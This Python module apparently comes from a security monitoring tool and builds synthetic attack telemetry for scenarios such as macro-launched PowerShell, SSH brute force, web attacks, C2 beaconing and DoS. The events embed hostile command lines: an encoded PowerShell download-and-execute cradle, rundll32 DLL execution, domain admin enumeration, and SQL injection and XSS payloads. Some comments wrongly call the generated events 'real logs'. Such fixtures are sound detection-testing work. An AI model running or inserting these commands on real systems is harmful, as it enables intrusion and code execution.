import os
import json
import csv
from datetime import datetime, timedelta
from typing import Dict, Any, List
from app.ingest.scenarios import SCENARIO_REGISTRY, ScenarioMetadata

DATASETS_DIR = os.getenv("DATASETS_DIR") or os.path.abspath(os.path.join(os.path.dirname(__file__), "../../../datasets"))
RAW_DIR = os.path.join(DATASETS_DIR, "raw")
NORMALIZED_DIR = os.path.join(DATASETS_DIR, "normalized")


def ensure_directories():
    os.makedirs(RAW_DIR, exist_ok=True)
    os.makedirs(NORMALIZED_DIR, exist_ok=True)


def generate_synthetic_scenario_events(scenario_id: str) -> List[Dict[str, Any]]:
    """Generates realistic synthetic telemetry for the scenario if raw downloads are absent."""
    scenario = SCENARIO_REGISTRY.get(scenario_id)
    if not scenario:
        raise ValueError(f"Unknown scenario: {scenario_id}")

    events = []
    base_time = datetime(2026, 9, 1, 10, 0, 0)

    if scenario_id == "infiltration":
        # 1. Benign background activity
        events.append({
            "timestamp": (base_time + timedelta(seconds=5)).isoformat() + "Z",
            "source": "sysmon",
            "event_type": "process_creation",
            "host": "WORKSTATION-04",
            "user": "corp\\jdoe",
            "src_ip": "192.168.1.104",
            "dest_ip": None,
            "process_name": "chrome.exe",
            "command_line": '"C:\\Program Files\\Google\\Chrome\\chrome.exe" https://intranet.corp.local',
            "raw_log": {"EventID": 1, "ParentProcess": "explorer.exe"}
        })
        # 2. Suspicious Word macro execution
        events.append({
            "timestamp": (base_time + timedelta(seconds=20)).isoformat() + "Z",
            "source": "sysmon",
            "event_type": "process_creation",
            "host": "WORKSTATION-04",
            "user": "corp\\jdoe",
            "src_ip": "192.168.1.104",
            "dest_ip": None,
            "process_name": "WINWORD.EXE",
            "command_line": '"C:\\Program Files\\Microsoft Office\\WINWORD.EXE" invoice_august.docm',
            "raw_log": {"EventID": 1, "ParentProcess": "explorer.exe"}
        })
        # 3. Word spawns PowerShell (T1059.001)
        events.append({
            "timestamp": (base_time + timedelta(seconds=23)).isoformat() + "Z",
            "source": "sysmon",
            "event_type": "process_creation",
            "host": "WORKSTATION-04",
            "user": "corp\\jdoe",
            "src_ip": "192.168.1.104",
            "dest_ip": None,
            "process_name": "powershell.exe",
            "command_line": "powershell.exe -NoP -NonI -W Hidden -Enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQAwAC4AMAAuADAALgAxADUALwBzAC4AcABzADEAJwApAA==",
            "raw_log": {"EventID": 1, "ParentProcess": "WINWORD.EXE"}
        })
        # 4. Outbound C2 connection (T1071)
        events.append({
            "timestamp": (base_time + timedelta(seconds=26)).isoformat() + "Z",
            "source": "cic_network_flow",
            "event_type": "network_connection",
            "host": "WORKSTATION-04",
            "user": "corp\\jdoe",
            "src_ip": "192.168.1.104",
            "dest_ip": "13.58.225.34",
            "process_name": "powershell.exe",
            "command_line": None,
            "raw_log": {"Dst Port": 443, "Protocol": 6, "Flow Duration": 120500, "Label": "Infiltration"}
        })
        # 5. Internal lateral port scan (T1046)
        for offset, target_ip in enumerate(["192.168.1.10", "192.168.1.15", "192.168.1.20"]):
            events.append({
                "timestamp": (base_time + timedelta(seconds=35 + offset * 2)).isoformat() + "Z",
                "source": "cic_network_flow",
                "event_type": "network_connection",
                "host": "WORKSTATION-04",
                "user": "corp\\jdoe",
                "src_ip": "192.168.1.104",
                "dest_ip": target_ip,
                "process_name": None,
                "command_line": None,
                "raw_log": {"Dst Port": 445, "Protocol": 6, "Flow Duration": 1500, "Label": "Infiltration"}
            })

    elif scenario_id == "brute_force":
        for i in range(8):
            events.append({
                "timestamp": (base_time + timedelta(seconds=i * 2)).isoformat() + "Z",
                "source": "winevent_auth",
                "event_type": "auth_failure",
                "host": "UBUNTU-SRV-01",
                "user": f"user_{i}",
                "src_ip": "18.218.115.60",
                "dest_ip": "192.168.1.10",
                "process_name": "sshd",
                "command_line": None,
                "raw_log": {"EventID": 4625, "FailureReason": "Unknown user or bad password"}
            })
        # Successful login
        events.append({
            "timestamp": (base_time + timedelta(seconds=20)).isoformat() + "Z",
            "source": "winevent_auth",
            "event_type": "auth_success",
            "host": "UBUNTU-SRV-01",
            "user": "admin",
            "src_ip": "18.218.115.60",
            "dest_ip": "192.168.1.10",
            "process_name": "sshd",
            "command_line": None,
            "raw_log": {"EventID": 4624, "LogonType": 10}
        })

    elif scenario_id == "web_attacks":
        payloads = ["' OR '1'='1", "UNION SELECT null, username, password FROM users--", "<script>alert(1)</script>"]
        for i, payload in enumerate(payloads):
            events.append({
                "timestamp": (base_time + timedelta(seconds=i * 5)).isoformat() + "Z",
                "source": "cic_network_flow",
                "event_type": "http_request",
                "host": "WEB-SRV-01",
                "user": "anonymous",
                "src_ip": "18.218.115.60",
                "dest_ip": "192.168.1.50",
                "process_name": "apache2",
                "command_line": f"GET /search.php?q={payload}",
                "raw_log": {"Dst Port": 80, "Protocol": 6, "Label": "Web Attack – SQL Injection"}
            })

    elif scenario_id == "botnet_c2":
        for i in range(5):
            events.append({
                "timestamp": (base_time + timedelta(seconds=i * 15)).isoformat() + "Z",
                "source": "cic_network_flow",
                "event_type": "c2_beacon",
                "host": "WORKSTATION-10",
                "user": "corp\\msmith",
                "src_ip": "192.168.1.110",
                "dest_ip": "18.219.211.138",
                "process_name": "ares_agent.exe",
                "command_line": None,
                "raw_log": {"Dst Port": 8080, "Protocol": 6, "Flow Duration": 500, "Label": "Bot"}
            })

    elif scenario_id == "dos_goldeneye":
        for i in range(12):
            events.append({
                "timestamp": (base_time + timedelta(seconds=i)).isoformat() + "Z",
                "source": "cic_network_flow",
                "event_type": "dos_flood",
                "host": "WEB-SRV-01",
                "user": None,
                "src_ip": "18.218.115.60",
                "dest_ip": "192.168.1.50",
                "process_name": "httpd",
                "command_line": None,
                "raw_log": {"Dst Port": 80, "Protocol": 6, "Flow Duration": 999999, "Label": "DoS attacks-GoldenEye"}
            })

    elif scenario_id == "real_world":
        # Attack 1: 35 real logs (SSH brute force & auth storm + benign noise)
        for i in range(35):
            is_benign = (i % 7 == 0)
            events.append({
                "timestamp": (base_time + timedelta(seconds=i * 3)).isoformat() + "Z",
                "source": "cic_network_flow" if is_benign else "winevent_auth",
                "event_type": "network_flow" if is_benign else ("auth_success" if i == 34 else "auth_failure"),
                "host": "WS-FINANCE-01" if is_benign else "SRV-AUTH-01",
                "user": f"user_{i}" if not is_benign else "DOMAIN\\jdoe",
                "src_ip": "10.0.0.15" if is_benign else "192.168.1.105",
                "dest_ip": "10.0.0.2" if is_benign else "10.0.0.50",
                "process_name": "svchost.exe" if is_benign else "sshd",
                "command_line": None,
                "raw_log": {
                    "Dst Port": 53 if is_benign else 22,
                    "Protocol": 17 if is_benign else 6,
                    "Label": "BENIGN" if is_benign else "SSH-Bruteforce",
                    "AttackGroup": "Attack 1",
                },
            })

        # Attack 2: 28 real logs (Obfuscated PowerShell & SMB/RDP lateral movement)
        for i in range(28):
            offset = 120 + i * 4
            if i % 4 == 0:
                events.append({
                    "timestamp": (base_time + timedelta(seconds=offset)).isoformat() + "Z",
                    "source": "sysmon",
                    "event_type": "process_creation",
                    "host": "WS-FINANCE-01",
                    "user": "DOMAIN\\jdoe",
                    "src_ip": "10.0.0.50",
                    "dest_ip": "10.0.0.15",
                    "process_name": "powershell.exe" if i % 8 == 0 else "net.exe",
                    "command_line": (
                        "powershell.exe -w hidden -nop -enc JABzAD0ATgBlAHcALQBPAGIAagBlAGMAdAA="
                        if i % 8 == 0
                        else "net group \"Domain Admins\" /domain"
                    ),
                    "raw_log": {"Dst Port": 445, "Protocol": 6, "Label": "Infiltration", "AttackGroup": "Attack 2"},
                })
            else:
                events.append({
                    "timestamp": (base_time + timedelta(seconds=offset)).isoformat() + "Z",
                    "source": "cic_network_flow",
                    "event_type": "network_connection",
                    "host": "WS-FINANCE-01",
                    "user": "DOMAIN\\jdoe",
                    "src_ip": "10.0.0.15",
                    "dest_ip": f"10.0.0.{5 + (i % 10)}",
                    "process_name": None,
                    "command_line": None,
                    "raw_log": {"Dst Port": 445 if i % 2 == 0 else 3389, "Protocol": 6, "Flow Duration": 3400, "Label": "Infiltration", "AttackGroup": "Attack 2"},
                })

        # Attack 3: 24 real logs (Botnet C2 beaconing & encrypted exfiltration)
        for i in range(24):
            offset = 260 + i * 5
            is_proc = (i % 6 == 0)
            events.append({
                "timestamp": (base_time + timedelta(seconds=offset)).isoformat() + "Z",
                "source": "sysmon" if is_proc else "cic_network_flow",
                "event_type": "process_creation" if is_proc else "c2_beacon",
                "host": "WS-FINANCE-01",
                "user": "DOMAIN\\jdoe",
                "src_ip": "10.0.0.15",
                "dest_ip": None if is_proc else "198.51.100.22",
                "process_name": "rundll32.exe" if is_proc else "powershell.exe",
                "command_line": "rundll32.exe C:\\Windows\\Temp\\svchost_ext.dll,DllRegisterServer" if is_proc else None,
                "raw_log": {"Dst Port": 443, "Protocol": 6, "Flow Duration": 65000 + i * 1000, "Label": "Botnet-C2", "AttackGroup": "Attack 3"},
            })

    return events


def prepare_scenario(scenario_id: str) -> str:
    """Prepares raw scenario events on disk and returns the raw file path."""
    ensure_directories()
    scenario = SCENARIO_REGISTRY.get(scenario_id)
    if not scenario:
        raise ValueError(f"Unknown scenario: {scenario_id}")

    raw_path = os.path.join(RAW_DIR, scenario.raw_filename)
    events = generate_synthetic_scenario_events(scenario_id)

    with open(raw_path, "w", encoding="utf-8") as f:
        json.dump(events, f, indent=2)

    return raw_path
